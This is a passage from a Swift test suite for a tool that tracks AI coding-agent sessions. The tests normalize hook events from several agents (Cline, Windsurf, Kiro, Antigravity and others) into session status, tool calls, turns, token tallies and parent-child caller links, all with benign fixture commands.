        #expect(s.status == .running && s.subagents.map(\.id) == ["coder"])

        let done = fold([
            kimi("SubagentStop", ["agent_name": .string("coder")], at: 6),
            kimi("PostToolUse", agent, at: 7),
            kimi("Stop", at: 8),
        ], into: s)
        #expect(done.subagents.isEmpty && done.status == .idle)
    }

    @Test func clineCliAndVSCode() {
        // CLI: the session is the root session; tool calls carry ids.
        func cli(_ event: String, _ f: [String: JSONValue] = [:], at: TimeInterval = 0) -> HookEnvelope {
            env(.cline, event, ["taskId": .string("t1"), "hookName": .string(event),
                                "sessionContext": .object(["rootSessionId": .string("root1")]),
                                "workspaceRoots": .array([.string("/tmp/proj")]), "agent_id": .string("main")]
                .merging(f) { $1 }, at: at)
        }
        let call: JSONValue = .object(["id": .string("c1"), "name": .string("run_commands"), "input": .object(["commands": .string("ls")])])
        let s = fold([
            cli("TaskStart"),
            cli("UserPromptSubmit", ["userPromptSubmit": .object(["prompt": .string("list files")])], at: 1),
            cli("PreToolUse", ["tool_call": call], at: 2),
            // A sub-agent's tool shows up under the root session; its task end does not end the turn.
            cli("PreToolUse", ["parent_agent_id": .string("main"), "agent_id": .string("sub1"),
                               "tool_call": .object(["id": .string("c2"), "name": .string("read_files"), "input": .object([:])])], at: 3),
            cli("TaskComplete", ["parent_agent_id": .string("main"), "agent_id": .string("sub1")], at: 4),
        ])
        #expect(s.id == "cline:root1" && s.cwd == "/tmp/proj" && s.title == "list files")
        #expect(s.status == .running)
        let done = fold([
            cli("PostToolUse", ["tool_result": .object(["id": .string("c1"), "name": .string("run_commands"),
                                                        "output": .string("a b"), "error": .null])], at: 5),
            cli("TaskComplete", ["turn": .object(["outputText": .string("Two files."), "status": .string("completed")])], at: 6),
        ], into: s)
        #expect(done.tools.first { $0.id == "c1" }?.isRunning == false && done.tools.first { $0.id == "c1" }?.output == "a b")
        #expect(done.status == .idle && done.turns.last?.lastMessage == "Two files.")
        // The SDK's ask tool waits on the user; a CLI shutdown after Esc is not a session end.
        let asked = fold([
            cli("UserPromptSubmit", ["userPromptSubmit": .object(["prompt": .string("next")])], at: 7),
            cli("PreToolUse", ["tool_call": .object(["id": .string("c3"), "name": .string("ask_question"),
                                                    "input": .object(["question": .string("Which?")])])], at: 8),
        ], into: done)
        #expect(asked.status == .needsInput)
        let cancelled = fold([cli("TaskCancel", at: 9), cli("SessionShutdown", at: 10)], into: asked)
        #expect(cancelled.status == .idle && cancelled.turns.last?.interrupted == true)

        // VS Code: no tool id and no root session; start and end pair by input.
        func vs(_ event: String, _ f: [String: JSONValue] = [:], at: TimeInterval = 0) -> HookEnvelope {
            env(.cline, event, ["taskId": .string("t9"), "hookName": .string(event)].merging(f) { $1 }, at: at)
        }
        let params: JSONValue = .object(["path": .string("a.swift")])
        let v = fold([
            vs("PreToolUse", ["preToolUse": .object(["toolName": .string("read_file"), "parameters": params])]),
            vs("PostToolUse", ["postToolUse": .object(["toolName": .string("read_file"), "parameters": params,
                                                       "result": .string("denied")])], at: 1),
            vs("PreToolUse", ["preToolUse": .object(["toolName": .string("ask_followup_question"),
                                                     "parameters": .object(["question": .string("Which file?")])])], at: 2),
        ])
        #expect(v.id == "cline:t9")
        #expect(v.tools.first?.isError == true && v.tools.first?.output == "denied")
        #expect(v.status == .needsInput)
        let ended = fold([vs("TaskComplete", ["taskComplete": .object(["taskMetadata": .object(["result": .string("ok")])])], at: 3)], into: v)
        #expect(ended.turns.last?.lastMessage == "ok")
    }

    @Test func windsurfActions() {
        func ws(_ action: String, _ info: [String: JSONValue], at: TimeInterval = 0) -> HookEnvelope {
            env(.windsurf, action, ["agent_action_name": .string(action), "trajectory_id": .string("traj1"),
                                    "execution_id": .string("x"), "tool_info": .object(info)], at: at)
        }
        let s = fold([
            ws("pre_user_prompt", ["user_prompt": .string("build it")]),
            ws("pre_run_command", ["command_line": .string("make"), "cwd": .string("/tmp/proj")], at: 1),
        ])
        #expect(s.id == "windsurf:traj1" && s.title == "build it" && s.cwd == "/tmp/proj")
        #expect(s.latestTool?.name == "bash" && s.latestTool?.isRunning == true)
        let missingCommand = fold([ws("post_run_command", ["cwd": .string("/tmp/proj")], at: 2)], into: s)
        #expect(missingCommand.runningTools.isEmpty)
        let done = fold([
            ws("post_run_command", ["command_line": .string("make"), "cwd": .string("/tmp/proj")], at: 2),
            ws("pre_mcp_tool_use", ["mcp_server_name": .string("gh"), "mcp_tool_name": .string("search"),
                                    "mcp_tool_arguments": .object(["q": .string("x")])], at: 3),
            ws("post_mcp_tool_use", ["mcp_server_name": .string("gh"), "mcp_tool_name": .string("search"),
                                     "mcp_tool_arguments": .object(["q": .string("x")]), "mcp_result": .string("3 hits")], at: 4),
            ws("post_cascade_response", ["response": .string("Built.")], at: 5),
        ], into: s)
        #expect(done.tools.allSatisfy { !$0.isRunning })
        #expect(done.latestTool?.name == "mcp__gh__search" && done.latestTool?.output == "3 hits")
        #expect(done.status == .idle && done.turns.last?.lastMessage == "Built.")
    }

    @Test func ompUsesPluginSchema() {
        let p: [String: JSONValue] = ["session_id": .string("/s/omp.jsonl"), "transcript_path": .string("/s/omp.jsonl")]
        let s = fold([
            env(.omp, "prompt", p.merging(["prompt": .string("hi")]) { $1 }),
            env(.omp, "tool_start", p.merging(["id": .string("t1"), "tool": .string("ask"), "input": .object([:])]) { $1 }, at: 1),
            env(.omp, "needs_input", p.merging(["message": .string("Waiting for your answer")]) { $1 }, at: 2),
        ])
        #expect(s.status == .needsInput)
        let done = fold([
            env(.omp, "tool_end", p.merging(["id": .string("t1"), "tool": .string("ask")]) { $1 }, at: 3),
            env(.omp, "turn_end", p.merging(["message": .string("Bye")]) { $1 }, at: 4),
        ], into: s)
        #expect(done.status == .idle && done.turns.last?.lastMessage == "Bye")
    }

    @Test func zcodeAndKiro() {
        let tmp = "/var/folders/x/zcode-hook-123.jsonl"
        let z = Normalizer.normalize(env(.zcode, "Stop", ["session_id": .string("z1"), "hook_event_name": .string("Stop"),
                                                         "transcript_path": .string(tmp), "last_assistant_message": .string("Done.")]))
        #expect(z.count == 1 && z[0].transcriptPath == nil)
        #expect(z.first?.kind == .turnEnd(lastMessage: "Done."))

        // Kiro sends no tool id: start and end pair through the synthetic one.
        let input: JSONValue = .object(["path": .string("README.md")])
        func kiro(_ event: String, _ f: [String: JSONValue] = [:], at: TimeInterval = 0) -> HookEnvelope {
            env(.kiro, event, ["session_id": .string("r1"), "hook_event_name": .string(event)].merging(f) { $1 }, at: at)
        }
        let s = fold([
            kiro("UserPromptSubmit", ["prompt": .string("read it")]),
            kiro("PreToolUse", ["tool_name": .string("read"), "tool_input": input], at: 1),
            kiro("PostToolUse", ["tool_name": .string("read"), "tool_input": input, "tool_response": .string("hi")], at: 2),
            kiro("Stop", at: 3),
        ])
        #expect(s.tools.count == 1 && s.latestTool?.isRunning == false && s.latestTool?.output == "hi")
        #expect(s.status == .idle)
    }

    @Test func antigravityLifecycleAndMultiStepTurn() {
        func ag(_ event: String, _ extra: [String: JSONValue] = [:], at: TimeInterval = 0) -> HookEnvelope {
            var payload: [String: JSONValue] = [
                "conversationId": .string("conv-123"),
                "hookEventName": .string(event),
                "workspacePaths": .array([.string("/tmp/proj")]),
                "transcriptPath": .string("/tmp/home/.gemini/antigravity/brain/conv-123/.system_generated/logs/transcript.jsonl"),
                "modelName": .string("gemini-4"),
            ]
            for (k, v) in extra { payload[k] = v }
            return env(.antigravity, event, payload, at: at)
        }

        // Single user prompt spanning multiple PreInvocation -> PreToolUse -> PostToolUse loops
        // must stay ONE uninterrupted turn until Stop arrives.
        let mid = fold([
            ag("SessionStart", at: 0),
            ag("PreInvocation", ["invocationNum": .number(0), "lastUserInput": .string("Fix the test")], at: 1),
            ag("PreToolUse", ["stepIdx": .number(2), "toolCall": .object([
                "id": .string("tc1"), "name": .string("run_command"),
                "args": .object(["CommandLine": .string("make test"), "Cwd": .string("/tmp/proj")]),
            ])], at: 2),
            ag("PostToolUse", ["stepIdx": .number(2), "error": .string(""), "toolCall": .object([
                "id": .string("tc1"), "name": .string("run_command"),
                "args": .object(["CommandLine": .string("make test")]),
            ])], at: 3),
            ag("PreInvocation", ["invocationNum": .number(1), "lastUserInput": .string("Fix the test")], at: 4),
            ag("PreToolUse", ["stepIdx": .number(4), "toolCall": .object([
                "id": .string("tc2"), "name": .string("replace_file_content"),
                "args": .object(["TargetFile": .string("/tmp/proj/App.swift")]),
            ])], at: 5),
            ag("PostToolUse", ["stepIdx": .number(4), "error": .string("target not found"), "toolCall": .object([
                "id": .string("tc2"), "name": .string("replace_file_content"),
                "args": .object(["TargetFile": .string("/tmp/proj/App.swift")]),
            ])], at: 6),
        ])
        #expect(mid.id == "antigravity:conv-123")
        #expect(mid.cwd == "/tmp/proj" && mid.title == "Fix the test")
        #expect(mid.turns.count == 1 && mid.turns[0].interrupted == nil && mid.turns[0].endedAt == nil)
        #expect(mid.tools.count == 2)
        #expect(mid.tools[0].summary == "make test" && mid.tools[0].isError == false)
        #expect(mid.tools[1].summary == "/tmp/proj/App.swift" && mid.tools[1].isError == true && mid.tools[1].output == "target not found")
        #expect(ToolKind.of(mid.tools[0].name, summary: mid.tools[0].summary) == .verify)
        #expect(ToolKind.of(mid.tools[1].name, summary: mid.tools[1].summary) == .edit)

        // ask_question and ask_permission move the session to needsInput, and PostToolUse resumes it.
        let asked = fold([
            ag("PreToolUse", ["toolCall": .object([
                "id": .string("tc3"), "name": .string("ask_question"),
                "args": .object(["questions": .array([.object(["question": .string("Which branch?")])])]),
            ])], at: 7),
        ], into: mid)
        #expect(asked.status == .needsInput && asked.needsInputMessage == "Which branch?")
        let answered = fold([
            ag("PostToolUse", ["toolCall": .object(["id": .string("tc3"), "name": .string("ask_question"), "args": .object([:])])], at: 8),
            ag("PreToolUse", ["toolCall": .object([
                "id": .string("tc4"), "name": .string("ask_permission"),
                "args": .object(["Action": .string("write"), "Target": .string("/etc/hosts"), "Reason": .string("Update local host entry")]),
            ])], at: 9),
        ], into: asked)
        #expect(answered.status == .needsInput && answered.needsInputMessage == "Update local host entry")

        // Normal Stop finishes the turn as to-review (idle with unreadSince).
        let done = fold([
            ag("PostToolUse", ["toolCall": .object(["id": .string("tc4"), "name": .string("ask_permission"), "args": .object([:])])], at: 10),
            ag("Stop", ["terminationReason": .string("NO_TOOL_CALL"), "fullyIdle": .bool(true)], at: 11),
        ], into: answered)
        #expect(done.status == .idle && done.unreadSince == t0.addingTimeInterval(11))
        #expect(done.turns.count == 1 && done.turns[0].interrupted == nil)

        // A second turn with the exact same prompt text after Stop opens Turn 2 cleanly.
        let turn2 = fold([
            ag("PreInvocation", ["invocationNum": .number(0), "lastUserInput": .string("Fix the test")], at: 15),
        ], into: done)
        #expect(turn2.turns.count == 2 && turn2.status == .running)

        // USER_CANCELED marks the turn interrupted and sends no done alert.
        let canceled = fold([
            ag("Stop", ["terminationReason": .string("USER_CANCELED"), "fullyIdle": .bool(true)], at: 18),
        ], into: turn2)
        #expect(canceled.status == .idle && canceled.turns[1].interrupted == true)
        #expect(Alerts.between(turn2, canceled) == nil)

        // Desktop app session has no CLI resume command even if launched from a terminal; CLI uses `agy --conversation`.
        #expect(done.isAntigravityApp && done.resumeCommand == nil)
        var inheritedTerm = done
        inheritedTerm.terminal = TerminalContext(termProgram: "waveterm", waveBlockId: "b1")
        #expect(inheritedTerm.isAntigravityApp && inheritedTerm.resumeCommand == nil)
        var cliSession = done
        cliSession.transcriptPath = "/tmp/home/.gemini/antigravity-cli/brain/conv-123/.system_generated/logs/transcript.jsonl"
        #expect(!cliSession.isAntigravityApp && cliSession.resumeCommand == "agy --conversation 'conv-123'")
        // Without a transcriptPath, terminal presence disambiguates CLI vs desktop app consistently.
        var noTranscriptApp = SessionState(agent: .antigravity, sessionId: "conv-123", at: t0)
        #expect(noTranscriptApp.isAntigravityApp && noTranscriptApp.resumeCommand == nil)
        noTranscriptApp.terminal = TerminalContext(termProgram: "iTerm.app")
        #expect(!noTranscriptApp.isAntigravityApp && noTranscriptApp.resumeCommand == "agy --conversation 'conv-123'")

        // Parallel tool batch [ask_permission, view_file]: second tool must not clear `.needsInput`
        // while `ask_permission` is still running.
        let parallel = fold([
            ag("PreInvocation", ["invocationNum": .number(0), "lastUserInput": .string("Check files")], at: 20),
            ag("PreToolUse", ["toolCall": .object([
                "id": .string("p1"), "name": .string("ask_permission"),
                "args": .object(["Reason": .string("Allow network access")]),
            ])], at: 21),
            ag("PreToolUse", ["toolCall": .object([
                "id": .string("p2"), "name": .string("view_file"),
                "args": .object(["AbsolutePath": .string("/tmp/proj/README.md")]),
            ])], at: 22),
            ag("PostToolUse", ["toolCall": .object([
                "id": .string("p2"), "name": .string("view_file"), "args": .object([:]),
            ])], at: 23),
        ], into: canceled)
        #expect(parallel.status == .needsInput && parallel.needsInputMessage == "Allow network access")

        // Late spooled PreInvocation from Turn 1 must not corrupt a newer active turn.
        let afterLate = fold([
            ag("PreInvocation", ["invocationNum": .number(1), "lastUserInput": .string("Fix the test")], at: 4),
        ], into: parallel)
        #expect(afterLate.turns.count == parallel.turns.count && afterLate.turns.last?.prompt == "Check files")

        // Workspace-less conversation must not adopt `~/.gemini/config` as its cwd.
        let noWs = HookEnvelope(agent: .antigravity, event: "PreInvocation", receivedAt: t0,
                                cwd: "/Users/me/.gemini/config",
                                payload: .object(["conversationId": .string("c-nows"), "workspacePaths": .array([]),
                                                  "lastUserInput": .string("hi")]))
        #expect(Normalizer.normalize(noWs).first?.cwd == nil)

        // Nested invoke_subagent summary & read_url_content classification.
        let subInput: JSONValue = .object(["Subagents": .array([.object(["Role": .string("Code Reviewer"), "Prompt": .string("Review")])])])
        #expect(ToolSummary.summarize(tool: "invoke_subagent", input: subInput) == "Code Reviewer")
        #expect(ToolKind.of("read_url_content", summary: "https://example.com") == .web)
    }

    @Test func antigravityTranscriptTally() {
        let lines = [
            #"{"step_index":0,"source":"USER_EXPLICIT","type":"USER_INPUT","content":"hello"}"#,
            #"{"step_index":1,"source":"MODEL","type":"PLANNER_RESPONSE","input_tokens":20257,"cache_read_tokens":0,"output_tokens":1051,"tool_calls":[{"name":"read_file","args":{}}]}"#,
            #"{"step_index":2,"source":"MODEL","type":"GENERIC","content":"mentions \"PLANNER_RESPONSE\" and \"USER_INPUT\" inside tool output"}"#,
            #"{"step_index":3,"source":"MODEL","type":"PLANNER_RESPONSE","input_tokens":2479,"cache_read_tokens":462075,"output_tokens":300,"content":"All done."}"#,
        ].joined(separator: "\n") + "\n"
        var tally = TranscriptTally(format: .antigravity)
        tally.consume(Data(lines.utf8))
        #expect(tally.usage.input == 22736)       // 20257 + 2479 (uncached input, disjoint from cache_read)
        #expect(tally.usage.cacheRead == 462075)
        #expect(tally.usage.output == 1351)
        #expect(tally.usage.context == 464554)    // 2479 + 462075
        #expect(tally.usage.toolCalls == 1 && tally.usage.tools["read_file"] == 1)
        #expect(tally.lastReply == "All done.")

        // Next user message clears lastReply until the new response arrives.
        tally.consume(Data(#"{"step_index":4,"type":"USER_INPUT","content":"next"}"#.utf8) + Data("\n".utf8))
        #expect(tally.lastReply == nil)
    }

    @Test func yaakCLIAntigravityHookOutputsRequiredJSON() throws {
        let fm = FileManager.default
        let candidates = [
            URL(fileURLWithPath: fm.currentDirectoryPath).appendingPathComponent(".build/out/Products/Debug/yaak"),
            URL(fileURLWithPath: fm.currentDirectoryPath).appendingPathComponent(".build/debug/yaak"),
            URL(fileURLWithPath: fm.currentDirectoryPath).appendingPathComponent(".build/arm64-apple-macosx/debug/yaak"),
            URL(fileURLWithPath: fm.currentDirectoryPath).appendingPathComponent(".build/x86_64-apple-macosx/debug/yaak"),
        ]
        guard let yaak = candidates.first(where: { fm.isExecutableFile(atPath: $0.path) }) else { return }

        let dir = URL(fileURLWithPath: "/tmp/yaak-ag-\(UUID().uuidString.prefix(8))")
        try fm.createDirectory(at: dir, withIntermediateDirectories: true)
        defer { try? fm.removeItem(at: dir) }
        let paths = Paths(environment: ["YAAK_HOME": dir.path])

        let cases: [(event: String, expectDecision: String?)] = [
            ("SessionStart", nil),
            ("PreInvocation", nil),
            ("PreToolUse", "allow"),
            ("PostToolUse", nil),
            ("Stop", "allow"),
        ]
        for (event, expectDecision) in cases {
            let p = Process()
            p.executableURL = yaak
            p.arguments = ["hook", "antigravity", event]
            p.environment = ["HOME": dir.path, "YAAK_HOME": dir.path]
            let inPipe = Pipe(), outPipe = Pipe()
            p.standardInput = inPipe
            p.standardOutput = outPipe
            p.standardError = FileHandle.nullDevice
            try p.run()
            let stdin = #"{"conversationId":"c-e2e","hookEventName":"\#(event)","lastUserInput":"test"}"#
            inPipe.fileHandleForWriting.write(Data(stdin.utf8))
            inPipe.fileHandleForWriting.closeFile()
            p.waitUntilExit()
            #expect(p.terminationStatus == 0, "event=\(event)")
            let outData = outPipe.fileHandleForReading.readDataToEndOfFile()
            let parsed = try JSONSerialization.jsonObject(with: outData) as? [String: Any]
            #expect(parsed != nil, "event=\(event) stdout must be valid JSON")
            #expect(parsed?["decision"] as? String == expectDecision, "event=\(event)")
        }
        var spooled: [WireRequest] = []
        Wire.drainSpool(paths: paths) { spooled.append($0) }
        #expect(spooled.count == cases.count)
        #expect(spooled.allSatisfy { $0.envelope.agent == .antigravity && $0.envelope.payload["conversationId"]?.string == "c-e2e" })

        // Nested `agy` invoked from an Antigravity tool shell overwrites ANTIGRAVITY_CONVERSATION_ID
        // with its own conversation ID while keeping ANTIGRAVITY_SOURCE_METADATA pointing at the caller.
        let nested = Process()
        nested.executableURL = yaak
        nested.arguments = ["hook", "antigravity", "SessionStart"]
        nested.environment = [
            "HOME": dir.path,
            "YAAK_HOME": dir.path,
            "ANTIGRAVITY_AGENT": "1",
            "ANTIGRAVITY_CONVERSATION_ID": "c-child",
            "ANTIGRAVITY_SOURCE_METADATA": #"{"tool":{"conversationId":"c-outer","stepIndex":12}}"#,
        ]
        let nIn = Pipe(), nOut = Pipe()
        nested.standardInput = nIn
        nested.standardOutput = nOut
        nested.standardError = FileHandle.nullDevice
        try nested.run()
        nIn.fileHandleForWriting.write(Data(#"{"conversationId":"c-child","hookEventName":"SessionStart"}"#.utf8))
        nIn.fileHandleForWriting.closeFile()
        nested.waitUntilExit()
        #expect(nested.terminationStatus == 0)
        var nestedSpooled: [WireRequest] = []
        Wire.drainSpool(paths: paths) { nestedSpooled.append($0) }
        #expect(nestedSpooled.count == 1)
        #expect(nestedSpooled.first?.envelope.callerSessionId == "antigravity:c-outer")
    }
}

@Suite struct Search {
    @Test func matchesNamePathPromptsAndReplies() {
        var s = SessionState(agent: .codex, sessionId: "abc123", at: Date())
        s.cwd = "/Users/me/GitHub/YaaKanban"
        s.turns = [Turn(id: 1, prompt: "fix the Telemetry send", startedAt: Date(), toolCount: 0, lastMessage: "Done: waits for a network")]
        s.peek = TranscriptPeek(lastReply: "看一下悬浮窗")
        for q in ["yaakanban", "TELEMETRY", "a network", "悬浮窗", "abc1", "codex"] { #expect(s.matches(q), "\(q)") }
        #expect(!s.matches("leverage"))
        s.customName = "Leverage rework"
        #expect(s.matches("leverage"))
    }
}

@Suite struct CallerLinkTests {
    private func session(_ agent: AgentKind, _ id: String, pid: Int32?, status: SessionStatus = .running,
                         lastEvent: TimeInterval = 0, parent: String? = nil) -> SessionState {
        var s = SessionState(agent: agent, sessionId: id, at: t0)
        s.agentPid = pid
        s.status = status
        s.lastEventAt = t0.addingTimeInterval(lastEvent)
        s.parentId = parent
        return s
    }

    /// Claude ran `codex exec` through Bash: codex → zsh → claude.
    @Test func agentStartedByAnotherAgentIsItsSubagent() {
        let claude = session(.claudeCode, "c", pid: 100)
        let codex = session(.codex, "x", pid: 300)
        #expect(CallerLink.caller(of: codex, ancestors: [200, 100, 50], among: [claude, codex]) == claude.id)
    }

    @Test func agentStartedByTheUserHasNoCaller() {
        let claude = session(.claudeCode, "c", pid: 100)
        let codex = session(.codex, "x", pid: 300)
        #expect(CallerLink.caller(of: codex, ancestors: [200, 50], among: [claude, codex]) == nil)
        #expect(CallerLink.caller(of: codex, ancestors: [], among: [claude, codex]) == nil)
    }

    /// Cursor's hooks run in the editor, which also hosts the terminal the user typed `claude` in.
    @Test func editorHostingTheTerminalIsNotACaller() {
        let cursor = session(.cursor, "u", pid: 100)
        let agy = session(.antigravity, "ag", pid: 100)
        let claude = session(.claudeCode, "c", pid: 300)
        #expect(CallerLink.caller(of: claude, ancestors: [200, 100], among: [cursor, claude]) == nil)
        #expect(CallerLink.caller(of: claude, ancestors: [200, 100], among: [agy, claude]) == nil)
    }

    @Test func envCallerExtractsAntigravityConversationId() {
        #expect(CallerLink.envCaller(environment: [
            "ANTIGRAVITY_AGENT": "1",
            "ANTIGRAVITY_CONVERSATION_ID": "fd280ca6-5060-45c2-8ed2-723b7f5a31e4"
        ]) == "antigravity:fd280ca6-5060-45c2-8ed2-723b7f5a31e4")
        #expect(CallerLink.envCaller(environment: [
            "ANTIGRAVITY_AGENT": "1",
            "ANTIGRAVITY_CONVERSATION_ID": "  conv-1 \n"
        ]) == "antigravity:conv-1")
        #expect(CallerLink.envCaller(environment: [
            "ANTIGRAVITY_CONVERSATION_ID": "conv-1"
        ]) == nil)
        #expect(CallerLink.envCaller(environment: [
            "ANTIGRAVITY_AGENT": "0",
            "ANTIGRAVITY_CONVERSATION_ID": "conv-1"
        ]) == nil)
        #expect(CallerLink.envCaller(environment: [
            "ANTIGRAVITY_AGENT": "1",
            "ANTIGRAVITY_CONVERSATION_ID": "   "
        ]) == nil)
    }

    /// When Antigravity invokes `agy` CLI via `run_command`, the child `agy` overwrites
    /// `ANTIGRAVITY_CONVERSATION_ID` with its own conversation ID when running its hooks, while
    /// keeping `ANTIGRAVITY_AGENT=1` and `ANTIGRAVITY_SOURCE_METADATA` intact from the caller's tool shell.
    @Test func envCallerPrefersAntigravitySourceMetadataWhenConversationIdIsOverwritten() {
        let nestedAgyEnv = [
            "ANTIGRAVITY_AGENT": "1",
            "ANTIGRAVITY_CONVERSATION_ID": "child-conv-id",
            "ANTIGRAVITY_SOURCE_METADATA": #"{"tool":{"conversationId":"outer-conv-id","stepIndex":77,"toolCall":{"id":"call_1","name":"run_command"}}}"#,
        ]
        #expect(CallerLink.envCaller(environment: nestedAgyEnv) == "antigravity:outer-conv-id")

        // Snake-case / top-level SourceMetadata shapes also extract the calling conversation ID.
        #expect(CallerLink.envCaller(environment: [
            "ANTIGRAVITY_AGENT": "1",
            "ANTIGRAVITY_CONVERSATION_ID": "child-conv-id",
            "ANTIGRAVITY_SOURCE_METADATA": #"{"tool":{"conversation_id":"outer-snake"}}"#,
        ]) == "antigravity:outer-snake")
        #expect(CallerLink.envCaller(environment: [
            "ANTIGRAVITY_AGENT": "1",
            "ANTIGRAVITY_CONVERSATION_ID": "child-conv-id",
            "ANTIGRAVITY_SOURCE_METADATA": #"{"conversationId":"outer-top"}"#,
        ]) == "antigravity:outer-top")
        #expect(CallerLink.envCaller(environment: [
            "ANTIGRAVITY_AGENT": "1",
            "ANTIGRAVITY_CONVERSATION_ID": "child-conv-id",
            "ANTIGRAVITY_SOURCE_METADATA": #"{"rootConversationId":"outer-root"}"#,
        ]) == "antigravity:outer-root")

        // Malformed or empty source metadata falls back cleanly to ANTIGRAVITY_CONVERSATION_ID.
        #expect(CallerLink.envCaller(environment: [
            "ANTIGRAVITY_AGENT": "1",
            "ANTIGRAVITY_CONVERSATION_ID": "fallback-conv",
            "ANTIGRAVITY_SOURCE_METADATA": "not-json",
        ]) == "antigravity:fallback-conv")
        #expect(CallerLink.envCaller(environment: [
            "ANTIGRAVITY_AGENT": "1",
            "ANTIGRAVITY_CONVERSATION_ID": "fallback-conv",
            "ANTIGRAVITY_SOURCE_METADATA": #"{"tool":{"conversationId":"  "}}"#,
        ]) == "antigravity:fallback-conv")

        // Without ANTIGRAVITY_AGENT=1 (e.g. a user terminal), source metadata alone never links.
        #expect(CallerLink.envCaller(environment: [
            "ANTIGRAVITY_CONVERSATION_ID": "child-conv-id",
            "ANTIGRAVITY_SOURCE_METADATA": #"{"tool":{"conversationId":"outer-conv-id"}}"#,
        ]) == nil)

        // End-to-end: nested `agy -p` folds under the outer Antigravity card and exits cleanly on SIGINT.
        let outer = session(.antigravity, "outer-conv-id", pid: 100)
        var child = session(.antigravity, "child-conv-id", pid: 350)
        let callerKey = CallerLink.envCaller(environment: nestedAgyEnv)
        child.parentId = CallerLink.caller(of: child, ancestors: [200, 100],
                                           callerSessionId: callerKey,
                                           among: [outer, child])
        if callerKey != nil && callerKey != child.id { child.calledByAgent = true }
        #expect(child.parentId == outer.id)
        #expect(child.calledByAgent == true)
        let afterExit = StuckDetector.evaluate(child, now: t0.addingTimeInterval(15), config: StuckConfig(),
                                               isAlive: { _ in false })
        #expect(afterExit?.status == .idle)
        #expect(afterExit?.stuckReason == nil)
    }

    @Test func envCalledByAgentMarksForeignToolShellsWithoutSelfTrigger() {
        #expect(CallerLink.envCalledByAgent(agent: .codex, environment: ["CLAUDECODE": "1"]))
        #expect(!CallerLink.envCalledByAgent(agent: .claudeCode, environment: ["CLAUDECODE": "1"]))
        #expect(CallerLink.envCalledByAgent(agent: .claudeCode, environment: ["ANTIGRAVITY_AGENT": "1"]))
        #expect(CallerLink.envCalledByAgent(agent: .custom, environment: ["ANTIGRAVITY_AGENT": "1"]))
        #expect(!CallerLink.envCalledByAgent(agent: .antigravity, environment: ["ANTIGRAVITY_AGENT": "1"]))
        #expect(!CallerLink.envCalledByAgent(agent: .claudeCode, environment: [:]))
    }

    /// Antigravity invoking `claude -p` via `run_command` sets ANTIGRAVITY_AGENT=1 +
    /// ANTIGRAVITY_CONVERSATION_ID, folding it under the Antigravity card even though `.antigravity`
    /// is in `hosts` (so interactive terminals stay independent).
    @Test func antigravityEnvCallerFoldsToolInvokedAgentAndAvoidsSelfParenting() {
        let agy = session(.antigravity, "ag-main", pid: 100)
        let claude = session(.claudeCode, "c1", pid: 300)
        let agyChild = session(.antigravity, "ag-cli", pid: 350)

        #expect(CallerLink.caller(of: claude, ancestors: [200, 100],
                                  callerSessionId: "antigravity:ag-main",
                                  among: [agy, claude]) == "antigravity:ag-main")
        // Even when the parent Antigravity session hasn't reported hooks, the explicit caller still links.
        #expect(CallerLink.caller(of: claude, ancestors: [],
                                  callerSessionId: "antigravity:ag-main",
                                  among: [claude]) == "antigravity:ag-main")
        // Self-reference never links; another Antigravity session (e.g. `agy` CLI) does.
        #expect(CallerLink.caller(of: agy, ancestors: [],
                                  callerSessionId: "antigravity:ag-main",
                                  among: [agy]) == nil)
        #expect(CallerLink.caller(of: agyChild, ancestors: [200, 100],
                                  callerSessionId: "antigravity:ag-main",
                                  among: [agy, agyChild]) == "antigravity:ag-main")
    }

    /// A CLI agent invoked by an Antigravity subagent or workflow worker folds directly under the
    /// root Antigravity card, while one invoked by a `/btw` side question folds under the side question.
    @Test func envCallerWalksToRootFoldingParentAndHandlesChainsAndCycles() {
        let root = session(.antigravity, "ag-root", pid: 100)
        let sub = session(.antigravity, "ag-sub", pid: 100, parent: root.id)
        let btw = session(.antigravity, "ag-btw", pid: 100, parent: nil)
        let claude = session(.claudeCode, "c1", pid: 200, parent: root.id)
        let codex = session(.codex, "x1", pid: 300)

        // Subagent already linked in `sessions`.
        #expect(CallerLink.caller(of: codex, ancestors: [250, 100],
                                  callerSessionId: sub.id,
                                  among: [root, sub, codex]) == root.id)
        // Subagent not yet in `sessions`, resolved via DB callback.
        #expect(CallerLink.caller(of: codex, ancestors: [],
                                  callerSessionId: "antigravity:ag-worker",
                                  among: [root, codex],
                                  resolveParent: { $0 == "antigravity:ag-worker" ? root.id : nil }) == root.id)
        // `/btw` side question stays top-level (`parentId == nil`), so its child folds under it.
        #expect(CallerLink.caller(of: codex, ancestors: [],
                                  callerSessionId: btw.id,
                                  among: [root, btw, codex]) == btw.id)
        // Chain: Antigravity -> claude -p (already folded under root) -> codex exec.
        #expect(CallerLink.caller(of: codex, ancestors: [200, 100],
                                  callerSessionId: root.id,
                                  among: [root, claude, codex]) == root.id)
        // Reverse chain: top-level Claude -> agy CLI (folded under Claude) -> codex exec (even reparented).
        let claudeTop = session(.claudeCode, "c-top", pid: 50)
        let agyFromClaude = session(.antigravity, "ag-sub-cli", pid: 120, parent: claudeTop.id)
        #expect(CallerLink.caller(of: codex, ancestors: [],
                                  callerSessionId: agyFromClaude.id,
                                  among: [claudeTop, agyFromClaude, codex]) == claudeTop.id)
        // Cycle guard never loops or returns self.
        #expect(CallerLink.rootCaller(from: "antigravity:a", excluding: codex.id, among: [],
                                      resolveParent: { $0 == "antigravity:a" ? "antigravity:b" : "antigravity:a" })
                == "antigravity:b")
    }

    @Test func nearestLiveTopLevelCallerWins() {
        let outer = session(.claudeCode, "outer", pid: 100)
        let inner = session(.codex, "inner", pid: 200)
        let gone = session(.claudeCode, "gone", pid: 150, status: .ended)
        let sub = session(.pi, "sub", pid: 180, parent: outer.id)
        let leaf = session(.opencode, "leaf", pid: 300)
        let all = [outer, inner, gone, sub, leaf]
        #expect(CallerLink.caller(of: leaf, ancestors: [250, 200, 180, 150, 100], among: all) == inner.id)
        #expect(CallerLink.caller(of: leaf, ancestors: [180, 150, 100], among: all) == outer.id)
    }

    /// After `/clear` one process holds the old and the new session; the latest one is calling.
    @Test func latestSessionOfTheCallingProcess() {
        let old = session(.claudeCode, "old", pid: 100, status: .idle, lastEvent: 0)
        let new = session(.claudeCode, "new", pid: 100, lastEvent: 60)
        let codex = session(.codex, "x", pid: 300)
        #expect(CallerLink.caller(of: codex, ancestors: [100], among: [old, new, codex]) == new.id)
    }

    @Test func ancestorsOfThisProcessEndBeforeLaunchd() {
        let chain = ProcessUtil.ancestors(of: getpid())
        #expect(chain.first == getppid())
